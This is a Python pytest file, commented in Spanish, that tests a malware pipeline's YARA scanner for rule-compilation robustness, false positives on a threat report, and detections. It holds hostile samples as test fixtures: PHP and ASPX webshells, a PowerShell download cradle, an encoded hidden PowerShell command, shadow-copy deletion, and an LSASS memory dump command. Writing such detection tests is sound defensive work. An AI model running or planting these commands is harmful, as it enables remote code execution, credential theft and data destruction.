"""Una regla YARA con un error no puede apagar todas las demás en silencio."""
from __future__ import annotations

import pytest

yara = pytest.importorskip("yara")

from malpipe.static import yara_scan  # noqa: E402


def test_un_fichero_roto_no_desactiva_los_demas(tmp_path):
    (tmp_path / "buena.yar").write_text('rule Buena { strings: $a = "MALPIPE-TEST" condition: $a }')
    (tmp_path / "rota.yar").write_text("rule Rota { strings: $a = condition: }")
    yara_scan._CACHE.clear()
    yara_scan.YARA_ERRORES.clear()
    hits = yara_scan.scan_yara(b"xx MALPIPE-TEST xx", str(tmp_path))
    assert [m.rule for m in hits] == ["Buena"]
    assert any(r.endswith("rota.yar") for r in yara_scan.YARA_ERRORES)


def test_las_reglas_del_repositorio_compilan():
    yara_scan._CACHE.clear()
    yara_scan.YARA_ERRORES.clear()
    yara_scan.scan_yara(b"", "rules")
    assert yara_scan.YARA_ERRORES == {}, yara_scan.YARA_ERRORES


# --- Lo que salta y lo que no -------------------------------------------------

import struct  # noqa: E402

# Partido en dos para que el antivirus no marque este fichero de pruebas.
EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR" + b"-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

INFORME = b"""Informe semanal de amenazas
Siguen activos LockBit, Conti, REvil (Sodinokibi), BlackCat/ALPHV y WannaCry
(WanaCrypt0r, @WanaDecryptor@, tasksche.exe, mssecsvc.exe). Notas de rescate vistas:
Restore-My-Files.txt y CONTI_README.txt. En el acceso inicial se usaron AsyncRAT,
njRAT, Remcos, Quasar, NanoCore, RedLine, AgentTesla, Lumma y Vidar; despues
Mimikatz (sekurlsa::logonpasswords, wdigest), Rubeus (asktgt, kerberoast),
Cobalt Strike y Sliver. APIs vistas: VirtualAllocEx, WriteProcessMemory,
CreateRemoteThread, NtUnmapViewOfSection, SetThreadContext, ResumeThread,
CreateProcessA, AmsiScanBuffer, IsDebuggerPresent, CheckRemoteDebuggerPresent.
"""


def _pe(*cadenas: bytes) -> bytes:
    """Lo minimo para las reglas que piden un PE: "MZ", e_lfanew en 0x3C y la
    firma "PE\\0\\0" donde apunta. Detras, las cadenas."""
    cabecera = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x40) + b"PE\x00\x00" + b"\x00" * 64
    return cabecera + b"\x00".join(cadenas)


def _reglas(data: bytes) -> dict[str, str]:
    yara_scan._CACHE.clear()
    yara_scan.YARA_ERRORES.clear()
    return {m.rule: m.meta.get("severity", "") for m in yara_scan.scan_yara(data, "rules")}


def test_un_informe_que_nombra_familias_no_salta_como_esas_familias():
    hits = _reglas(INFORME)
    assert [r for r, gravedad in hits.items() if gravedad == "high"] == [], hits


def test_las_mismas_cadenas_dentro_de_un_ejecutable_si_saltan():
    hits = _reglas(_pe(b"Restore-My-Files.txt", b".lockbit",
                       b"VirtualAllocEx", b"WriteProcessMemory", b"CreateRemoteThread"))
    assert {"Ransom_LockBit", "Inj_Classic_RemoteThread"} <= hits.keys()


@pytest.mark.parametrize("muestra, regla", [
    (b"<?php @eval($_POST['x']); ?>", "Webshell_PHP_Eval"),
    (b"<?php echo shell_exec($_GET['c']); ?>", "Webshell_PHP_System"),
    (b'<%@ Page Language="Jscript"%><%eval(Request.Item["p"],"unsafe");%>', "Webshell_China_Chopper"),
    (b"powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAA=", "Obf_Encoded_PowerShell"),
    (b"IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')", "C2_PowerShell_Download_Cradle"),
    (b"cmd /c vssadmin delete shadows /all /quiet", "Ransom_Shadow_Deletion"),
    (b"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\t\\l.dmp full", "Cred_LSASS_Dump"),
    (EICAR, "EICAR_Test_File"),
])
def test_positivos(muestra, regla):
    assert regla in _reglas(muestra)


def test_un_php_normal_no_es_una_webshell():
    php = b"<?php $nombre = htmlspecialchars($_POST['nombre']); system('date'); echo $nombre; ?>"
    assert [r for r in _reglas(php) if r.startswith("Webshell_")] == []
